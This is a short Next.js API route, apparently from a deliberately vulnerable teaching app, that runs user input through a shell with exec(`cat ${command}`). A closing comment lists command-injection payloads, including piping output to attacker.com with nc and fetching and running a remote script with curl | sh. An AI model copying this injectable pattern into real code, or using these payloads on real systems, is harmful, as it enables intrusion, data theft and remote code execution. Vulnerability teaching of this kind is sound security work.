import { NextRequest, NextResponse } from 'next/server'
import { exec } from 'child_process'
import { promisify } from 'util'

const execAsync = promisify(exec)

// VULNERABLE: Executing user input as shell command
export async function POST(request: NextRequest) {
    try {
        const { command } = await request.json()

        // VULNERABLE: Direct command execution
        const { stdout, stderr } = await execAsync(`cat ${command}`)

        return NextResponse.json({
            output: stdout || stderr,
            warning: 'This endpoint is vulnerable to command injection!'
        })
    } catch (error: any) {
        return NextResponse.json({
            error: error.message || 'Execution failed'
        }, { status: 500 })
    }
}

/*
VULNERABILITY DEMONSTRATION:

Attack examples that work:
1. file.txt; ls -la
   Executes: cat file.txt; ls -la

2. file.txt && whoami
   Executes: cat file.txt && whoami

3. file.txt | nc attacker.com 4444
   Pipes output to attacker's server

4. $(curl attacker.com/malware.sh | sh)
   Downloads and executes malware

SECURE SOLUTION: See comments in command-injection/page.tsx
*/
